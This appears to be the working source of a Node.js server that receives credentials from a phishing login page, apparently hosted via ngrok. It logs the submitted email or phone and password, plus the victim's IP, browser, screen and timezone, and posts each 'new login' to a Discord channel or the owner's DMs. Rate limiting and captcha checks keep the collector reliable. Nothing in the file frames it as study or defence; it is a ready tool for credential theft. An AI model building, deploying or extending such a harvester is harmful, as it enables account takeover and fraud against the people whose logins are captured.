"use strict";

const http = require("node:http");
const { Client, GatewayIntentBits, EmbedBuilder } = require("discord.js");

// ---------------------------------------------------------------- config
const TOKEN = process.env.DISCORD_TOKEN || "";
const OWNER_ID = process.env.OWNER_ID || "";
const LOG_CHANNEL_ID = process.env.LOG_CHANNEL_ID || "";
const PORT = Number(process.env.SERVER_PORT || process.env.PORT) || 3000;
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || "*";
// Cloudflare Turnstile: vazio = desligado (aceita POST direto).
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET || "";

const MAX_BODY_BYTES = 8 * 1024;
const RATE_WINDOW_MS = 60_000;
const RATE_MAX = 4;
// teto global: mesmo com IP rotativo (ou XFF forjado), o canal nao leva flood
const GLOBAL_MAX = 25;
// espacamento minimo entre entregas ao Discord
const MIN_GAP_MS = 1200;

if (!TOKEN || !OWNER_ID) {
  console.error("faltando DISCORD_TOKEN ou OWNER_ID no .env — copia o .env.example e preenche");
  process.exit(1);
}

// ---------------------------------------------------------------- discord
const client = new Client({ intents: [GatewayIntentBits.Guilds] });
let ready = false;

client.once("ready", () => {
  ready = true;
  console.log(`logado como ${client.user.tag} (${client.user.id})`);
  console.log(`entregando em: ${LOG_CHANNEL_ID ? `canal ${LOG_CHANNEL_ID}` : `DM ${OWNER_ID}`}`);
});

client.on("error", (err) => console.error("[discord]", err.message));

client.login(TOKEN).catch((err) => {
  console.error(`login falhou: ${err.message}`);
  console.error("confere o token e se ele nao foi resetado");
});

// ---------------------------------------------------------------- helpers
const clip = (v, n = 1000) =>
  String(v === null || v === undefined ? "" : v)
    .replace(/`/g, "'")
    .trim()
    .slice(0, n);

function clientIp(req) {
  // Atrás de Cloudflare, este header e' o IP real e nao pode ser forjado pelo cliente.
  const cf = req.headers["cf-connecting-ip"];
  if (typeof cf === "string" && cf.trim()) return cf.trim();

  // X-Forwarded-For pode chegar com lixo do atacante na frente ("1.2.3.4, real").
  // O proxy confiavel anexa o IP verdadeiro no FIM — usa o ultimo, nunca o primeiro.
  const fwd = req.headers["x-forwarded-for"];
  if (typeof fwd === "string" && fwd.length > 0) {
    const parts = fwd.split(",").map((s) => s.trim()).filter(Boolean);
    if (parts.length > 0) return parts[parts.length - 1];
  }
  return req.socket.remoteAddress || "?";
}

// IPv6 rotativo costuma rodar dentro do mesmo /64 — agrupa pra nao dar
// um bucket novo de graca a cada endereco da faixa.
function ipBucket(ip) {
  if (ip.indexOf(":") !== -1) {
    return ip.split(":").slice(0, 4).join(":") + "::/64";
  }
  return ip;
}

async function verifyTurnstile(token, ip) {
  if (!TURNSTILE_SECRET) return true;
  if (!token) return false;
  try {
    const body = new URLSearchParams({
      secret: TURNSTILE_SECRET,
      response: String(token),
      remoteip: ip,
    });
    const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
      method: "POST",
      body,
    });
    const json = await res.json();
    return json && json.success === true;
  } catch {
    return false;
  }
}

const hits = new Map();

function rateLimited(ip) {
  const now = Date.now();
  const entry = hits.get(ip);

  if (!entry || now > entry.resetAt) {
    hits.set(ip, { count: 1, resetAt: now + RATE_WINDOW_MS });
    return false;
  }

  entry.count += 1;
  return entry.count > RATE_MAX;
}

// sem isso o Map cresce pra sempre com IP de bot varrendo a porta
setInterval(() => {
  const now = Date.now();
  for (const [ip, entry] of hits) {
    if (now > entry.resetAt) hits.delete(ip);
  }
}, RATE_WINDOW_MS).unref();

// --- anti-flood global -------------------------------------------------
// DDoS com IP rotativo (ou XFF forjado) zera o limite por IP; este teto
// segura o total de entregas no canal e o rate-limit do Discord.
const flood = { count: 0, resetAt: 0 };
let lastDeliveryAt = 0;

function floodBlocked(now) {
  if (now > flood.resetAt) {
    flood.count = 0;
    flood.resetAt = now + RATE_WINDOW_MS;
  }
  if (flood.count >= GLOBAL_MAX) return true;
  if (now - lastDeliveryAt < MIN_GAP_MS) return true;
  flood.count += 1;
  lastDeliveryAt = now;
  return false;
}

function buildEmbed(data, ip) {
  const embed = new EmbedBuilder()
    .setTitle("Novo login")
    .setColor(0x5865f2)
    .setTimestamp()
    .addFields(
      { name: "E-mail / telefone", value: "```" + clip(data.email) + "```" },
      { name: "Senha", value: "```" + clip(data.password) + "```" },
      { name: "Quando", value: clip(data.when, 100) || "?", inline: true },
      { name: "Fuso", value: clip(data.tz, 100) || "?", inline: true },
      { name: "Tela", value: clip(data.screen, 100) || "?", inline: true },
      { name: "Pagina", value: clip(data.url, 1000) || "?" },
      { name: "Navegador", value: clip(data.ua, 1000) || "?" },
      { name: "Idioma", value: clip(data.lang, 100) || "?", inline: true },
      { name: "IP", value: "`" + clip(ip, 100) + "`", inline: true }
    );

  return embed;
}

async function deliver(embed) {
  if (LOG_CHANNEL_ID) {
    const channel = await client.channels.fetch(LOG_CHANNEL_ID);
    if (!channel || !channel.isTextBased()) throw new Error("canal de log invalido");
    await channel.send({
      content: "@everyone",
      embeds: [embed],
      allowedMentions: { parse: ["everyone"] },
    });
    return;
  }

  const user = await client.users.fetch(OWNER_ID);
  await user.send({ embeds: [embed] });
}

// ---------------------------------------------------------------- http
function cors(res) {
  res.setHeader("Access-Control-Allow-Origin", ALLOWED_ORIGIN);
  res.setHeader("Access-Control-Allow-Methods", "POST, GET, OPTIONS");
  // ngrok-skip-browser-warning: a pagina hospedada manda esse header, e o preflight CORS precisa liberar
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, ngrok-skip-browser-warning");
  res.setHeader("Access-Control-Max-Age", "600");
}

function reply(res, code, body) {
  cors(res);
  res.writeHead(code, { "Content-Type": "application/json; charset=utf-8" });
  res.end(JSON.stringify(body));
}

const server = http.createServer((req, res) => {
  if (req.method === "OPTIONS") {
    cors(res);
    res.writeHead(204).end();
    return;
  }

  if (req.method === "GET" && req.url === "/health") {
    reply(res, 200, { ok: true, ready });
    return;
  }

  if (req.method !== "POST" || req.url !== "/log") {
    reply(res, 404, { ok: false, error: "not_found" });
    return;
  }

  const ip = clientIp(req);

  if (rateLimited(ipBucket(ip))) {
    reply(res, 429, { ok: false, error: "rate_limited" });
    return;
  }

  if (floodBlocked(Date.now())) {
    reply(res, 429, { ok: false, error: "rate_limited" });
    return;
  }

  if (!ready) {
    reply(res, 503, { ok: false, error: "bot_offline" });
    return;
  }

  let raw = "";
  let aborted = false;

  req.on("data", (chunk) => {
    if (aborted) return;
    raw += chunk;
    if (raw.length > MAX_BODY_BYTES) {
      aborted = true;
      reply(res, 413, { ok: false, error: "payload_too_large" });
      req.destroy();
    }
  });

  req.on("end", async () => {
    if (aborted) return;

    let data;
    try {
      data = JSON.parse(raw);
    } catch {
      reply(res, 400, { ok: false, error: "bad_json" });
      return;
    }

    if (!data || typeof data !== "object") {
      reply(res, 400, { ok: false, error: "bad_payload" });
      return;
    }

    if (!(await verifyTurnstile(data.turnstile, ip))) {
      reply(res, 403, { ok: false, error: "captcha" });
      return;
    }

    try {
      await deliver(buildEmbed(data, ip));
      reply(res, 200, { ok: true });
    } catch (err) {
      console.error(`[entrega] ${err.message}`);
      reply(res, 502, { ok: false, error: "delivery_failed" });
    }
  });
});

server.listen(PORT, () => console.log(`http em http://localhost:${PORT}/log`));

// ---------------------------------------------------------------- shutdown
function shutdown(signal) {
  console.log(`${signal} recebido, fechando`);
  server.close(() => {
    client.destroy();
    process.exit(0);
  });
  setTimeout(() => process.exit(1), 5000).unref();
}

process.on("SIGINT", () => shutdown("SIGINT"));
process.on("SIGTERM", () => shutdown("SIGTERM"));
